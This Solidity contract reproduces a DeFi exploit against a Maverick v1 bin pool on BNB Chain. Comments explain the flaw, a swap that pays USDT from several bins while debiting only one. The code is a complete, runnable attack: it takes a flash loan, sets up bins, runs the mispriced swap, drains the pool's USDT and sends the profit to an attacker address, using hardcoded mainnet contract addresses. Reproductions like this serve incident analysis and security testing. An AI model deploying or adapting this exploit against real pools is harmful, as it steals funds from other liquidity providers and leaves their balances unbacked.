// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-04 Maverick v1 bin-pool incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a no-fee Lista Moolah flash loan
// supplies the USDT working capital and the WBNB is bought from the loan proceeds, so
// the contract starts empty and everything left after the loan is pulled back is profit.
//
// The Maverick v1 pool's swap pays USDT out of every bin the price crosses but debits
// only the one bin that actually holds the counter-asset. The attacker opens four bins
// at one tick, each recording the pool's whole USDT balance, but gives WBNB to just the
// kind-0 bin. A WBNB-in exact-output swap for twice the deposit pays out 2x the USDT yet
// debits only the kind-0 bin; removing all four bins returns 3x the USDT. The pool's real
// USDT is handed to the attacker while the other LPs' bins still record balances that are
// no longer backed.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMaverickPool {
    struct AddLiquidityParams {
        uint8 kind;
        int32 pos;
        bool isDelta;
        uint128 deltaA;
        uint128 deltaB;
    }

    struct RemoveLiquidityParams {
        uint128 binId;
        uint128 amount;
    }

    function addLiquidity(uint256 tokenId, AddLiquidityParams[] calldata params, bytes calldata data)
        external
        returns (uint256, uint256, bytes memory);
    function removeLiquidity(address recipient, uint256 tokenId, RemoveLiquidityParams[] calldata params)
        external
        returns (uint256, uint256, bytes memory);
    function swap(
        address recipient,
        uint256 amount,
        bool tokenAIn,
        bool exactOutput,
        uint256 sqrtPriceLimit,
        bytes calldata data
    ) external returns (uint256, uint256);
    function binPositions(int32 tick, uint256 kind) external view returns (uint128);
}

interface IPosition {
    function mint(address to) external returns (uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955); // tokenA
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c); // tokenB
    IMaverickPool constant POOL = IMaverickPool(0xAa35220cB1AEb447F5a400c3d5a64D227C319601);
    IPosition constant POSITION = IPosition(0x23Aeaf001E5DF9d7410EE6C6916f502b7aC8e9D0);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    uint256 constant LOAN = 2_318_285_893_806_204_786_047;
    uint256 constant USDT_IN = 5_519_725_937_633_820_919; // USDT swapped to WBNB on PancakeSwap
    uint256 constant WBNB_MIN = 2_759_862_968_816_910;
    uint128 constant POOL_USDT = 551_972_593_763_382_091_916; // the pool's whole USDT balance
    int32 constant TICK = 778;

    function run() external payable {
        // Flash-borrow the USDT working capital from Lista Moolah (no fee). The whole attack runs
        // inside the callback; Moolah pulls the loan back afterwards, so what is left is profit.
        MOOLAH.flashLoan(address(USDT), LOAN, "");
        USDT.approve(address(MOOLAH), 0);

        uint256 usdtProfit = USDT.balanceOf(address(this));
        uint256 wbnbProfit = WBNB.balanceOf(address(this));
        USDT.transfer(ATTACKER, usdtProfit);
        if (wbnbProfit > 0) WBNB.transfer(ATTACKER, wbnbProfit);
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "sender");

        // 1. Buy 0.0106 WBNB with 5.52 USDT on PancakeSwap (the WBNB the bins and the swap need).
        USDT.approve(address(ROUTER), USDT_IN);
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(USDT), address(WBNB));
        ROUTER.swapExactTokensForTokens(USDT_IN, WBNB_MIN, path, address(this), block.timestamp);
        USDT.approve(address(ROUTER), 0);

        // 2. Move the pool's tick from 774 to 778: add 0.000213 WBNB in one bin, swap against it, remove it.
        uint256 tokenId = POSITION.mint(address(this));
        add(tokenId, 0, 0, 212_763);
        POOL.swap(address(this), 212_763, true, true, 0, abi.encode(uint256(1)));
        remove(tokenId, 1);

        // 3. Four bins at tick 778 each recording the pool's whole USDT balance. Only the kind-0 bin is
        //    given WBNB; the other three get none, so the swap below cannot debit them.
        add(tokenId, 0, POOL_USDT, 1);
        add(tokenId, 1, POOL_USDT - 1000, 100);
        add(tokenId, 2, POOL_USDT - 1000, 100);
        add(tokenId, 3, POOL_USDT - 1000, 100);

        // 4. VULN: a WBNB-in exact-output swap for twice the deposit pays USDT out of all four bins but
        //    debits only the kind-0 bin. The three 0-WBNB bins keep their full USDT on the books.
        POOL.swap(address(this), 1_103_945_187_526_764_183_832, false, true, 0, abi.encode(uint256(0)));

        // 5. Remove all four bins: returns 3x the pool's USDT, draining the pool while its other LPs'
        //    bins still record balances that are no longer backed.
        remove(tokenId, 4);

        USDT.approve(address(MOOLAH), assets);
    }

    function add(uint256 tokenId, uint8 kind, uint128 a, uint128 b) internal {
        IMaverickPool.AddLiquidityParams[] memory p = new IMaverickPool.AddLiquidityParams[](1);
        p[0] = IMaverickPool.AddLiquidityParams(kind, TICK, false, a, b);
        POOL.addLiquidity(tokenId, p, "");
    }

    function remove(uint256 tokenId, uint256 n) internal {
        IMaverickPool.RemoveLiquidityParams[] memory p = new IMaverickPool.RemoveLiquidityParams[](n);
        for (uint256 k; k < n; k++) {
            p[k] = IMaverickPool.RemoveLiquidityParams(POOL.binPositions(TICK, k), type(uint128).max);
        }
        POOL.removeLiquidity(address(this), tokenId, p);
    }

    function addLiquidityCallback(uint256 amountA, uint256 amountB, bytes calldata) external {
        if (amountA > 0) USDT.transfer(msg.sender, amountA);
        if (amountB > 0) WBNB.transfer(msg.sender, amountB);
    }

    function swapCallback(uint256 amountToPay, uint256, bytes calldata data) external {
        if (abi.decode(data, (uint256)) == 1) USDT.transfer(msg.sender, amountToPay);
        else WBNB.transfer(msg.sender, amountToPay);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
